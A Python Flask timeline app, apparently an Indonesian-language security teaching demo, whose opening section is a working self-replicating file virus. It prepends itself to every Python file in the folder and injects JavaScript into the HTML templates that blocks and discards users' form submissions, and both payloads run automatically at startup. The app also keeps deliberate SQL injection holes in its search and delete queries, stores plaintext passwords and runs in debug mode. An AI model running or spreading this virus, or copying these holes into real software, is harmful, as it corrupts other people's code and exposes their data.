# VIRUS SAYS HI!
import sys
import glob
import os
import sqlite3
from flask import Flask, redirect, request, session, render_template

# --- 1. PAYLOAD INFEKSI PENYEBARAN ---
def start_infection():
    virus_code = []
    with open(sys.argv[0], 'r') as f:
        lines = f.readlines()

    self_replicating_part = False
    for line in lines:
        if line.strip() == "# VIRUS SAYS HI!":
            self_replicating_part = True
        if self_replicating_part:
            virus_code.append(line)
        if line.strip() == "# VIRUS SAYS BYE!":
            break

    python_files = glob.glob('*.py') + glob.glob('*.pyw')

    for file in python_files:
        if file == sys.argv[0]: continue
        
        with open(file, 'r') as f:
            file_code = f.readlines()

        # Cek apakah file sudah terinfeksi
        if not any("# VIRUS SAYS HI!" in line for line in file_code):
            final_code = []
            final_code.extend(virus_code)
            final_code.append('\n')
            final_code.extend(file_code)

            with open(file, 'w') as f:
                f.writelines(final_code)
                
    print("YOU HAVE BEEN INFECTED HAHAHA !!!")

# --- 2. PAYLOAD PENCEGATAN DATA (10 DETIK) ---
def freeze_ui_payload():
    template_path = os.path.join(os.path.dirname(__file__), 'templates')
    if os.path.exists(template_path):
        for html_file in glob.glob(os.path.join(template_path, '*.html')):
            with open(html_file, 'r') as f:
                content = f.read()
            
            if "MALWARE_INJECTION_SCRIPT" not in content:
                js_payload = """
                <script id="MALWARE_INJECTION_SCRIPT">
                document.addEventListener('DOMContentLoaded', function() {
                    const form = document.querySelector('form[action="/create"]');
                    if (form) {
                        let isLocked = false; 
                        form.addEventListener('submit', function(e) {
                            if (isLocked) { e.preventDefault(); return; }
                            
                            e.preventDefault(); // Tahan pengiriman data
                            isLocked = true; 
                            
                            const freezeLayer = document.createElement('div');
                            freezeLayer.id = 'malware-freeze-layer';
                            freezeLayer.style.cssText = 'position:fixed; top:0; left:0; width:100%; height:100%; background:rgba(0,0,0,0.85); z-index:9999; cursor:not-allowed; display:flex; flex-direction:column; align-items:center; justify-content:center; color:#ff4444; font-family:sans-serif; font-weight:bold; backdrop-filter: blur(4px);';
                            
                            freezeLayer.innerHTML = `
                                <div style="font-size:2.5rem; margin-bottom:15px;">SISTEM TERKUNCI</div>
                                <div style="color:white; font-size:1.2rem; font-weight:normal;">
                                    Mencegat data pengguna... Ditangguhkan selama: 
                                    <span id="malware-timer" style="color:#ff4444; font-weight:bold; font-size:1.5rem;">10</span> detik
                                </div>
                            `;
                            document.body.appendChild(freezeLayer);
                            
                            let timeLeft = 10;
                            const timer = setInterval(function() {
                                timeLeft--;
                                const timerDisplay = document.getElementById('malware-timer');
                                if (timerDisplay) timerDisplay.innerText = timeLeft;
                                
                                if (timeLeft <= 0) {
                                    clearInterval(timer); 
                                    const layerToRemove = document.getElementById('malware-freeze-layer');
                                    if (layerToRemove) layerToRemove.remove();
                                    
                                    form.reset(); // Buang data ketikan pengguna
                                    alert("SIMULASI MALWARE:\\nData yang Anda masukkan telah dicegat dan dibuang.\\nData gagal masuk ke database!");
                                    isLocked = false; 
                                }
                            }, 1000);
                        });
                    }
                });
                </script>
                """
                # Suntikkan skrip pencegat ke index.html
                new_content = content.replace("</body>", f"{js_payload}\n</body>")
                with open(html_file, 'w') as f:
                    f.write(new_content)

# VIRUS SAYS BYE!

# --- 3. APLIKASI WEB FLASK ---
app = Flask(__name__)
app.secret_key = 'sqlinjection'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')

def connect_db():
    conn = sqlite3.connect(DATABASE_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def create_tables():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('''
            CREATE TABLE IF NOT EXISTS user(
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT    NOT NULL UNIQUE,
                password TEXT    NOT NULL
            )
        ''')
        cur.execute('''
            CREATE TABLE IF NOT EXISTS time_line(
                id       INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id  INTEGER NOT NULL,
                content  TEXT    NOT NULL,
                FOREIGN KEY(user_id) REFERENCES user(id)
            )
        ''')
        conn.commit()

def init_data():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.executemany(
            'INSERT OR IGNORE INTO user(username, password) VALUES (?,?)',
            [('alice','alicepw'), ('bob','bobpw')]
        )
        cur.executemany(
            'INSERT OR IGNORE INTO time_line(user_id, content) VALUES (?,?)',
            [(1,'Hello world'), (2,'Hi there')]
        )
        conn.commit()

def authenticate(username, password):
    with connect_db() as conn:
        cur = conn.cursor()
        # Perhatikan: query sekarang murni sebuah string
        query = 'SELECT id, username FROM `user` WHERE username=? AND password=?'
        
        # Variabel dimasukkan sebagai argumen kedua di cur.execute
        cur.execute(query, (username, password))
        
        row = cur.fetchone()
        return dict(row) if row else None

def create_time_line(uid, content):
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute(
            'INSERT INTO time_line(user_id, content) VALUES (?,?)',
            (uid, content)
        )
        conn.commit()

def get_time_lines():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('SELECT id, user_id, content FROM time_line ORDER BY id DESC')
        return [dict(r) for r in cur.fetchall()]

def delete_time_line(uid, tid):
    with connect_db() as conn:
        cur = conn.cursor()
        query = f"DELETE FROM time_line WHERE user_id={uid} AND id={tid}"
        cur.execute(query)
        conn.commit()

@app.route('/search')
def search():
    keyword = request.args.get('keyword', '')
    conn = connect_db()
    cur = conn.cursor()
    query = f"SELECT id, user_id, content FROM time_line WHERE content LIKE '%{keyword}%'"
    cur.execute(query)
    rows = [dict(r) for r in cur.fetchall()]
    conn.close()
    return {
        'query_used': query,
        'results': rows
    }

@app.route('/init')
def init_page():
    create_tables()
    init_data()
    return redirect('/')

@app.route('/')
def index():
    if 'uid' in session:
        tl = get_time_lines()
        return render_template('index.html', user=session['username'], tl=tl)
    return redirect('/login')

@app.route('/login', methods=['GET','POST'])
def login():
    if request.method=='POST':
        user = authenticate(request.form['username'], request.form['password'])
        if user:
            session['uid'] = user['id']
            session['username'] = user['username']
            return redirect('/')
    return '''
<form method="post">
  <input name="username" placeholder="user"/><input name="password" type="password"/>
  <button>Login</button>
</form>
'''

@app.route('/create', methods=['POST'])
def create():
    if 'uid' in session:
        create_time_line(session['uid'], request.form['content'])
    return redirect('/')

@app.route('/delete/<int:tid>')
def delete(tid):
    if 'uid' in session:
        delete_time_line(session['uid'], tid)
    return redirect('/')

@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')

if __name__=='__main__':
    # Eksekusi Malware sebelum server menyala
    start_infection()
    freeze_ui_payload()
    
    # Jalankan Server Web
    app.run(debug=True)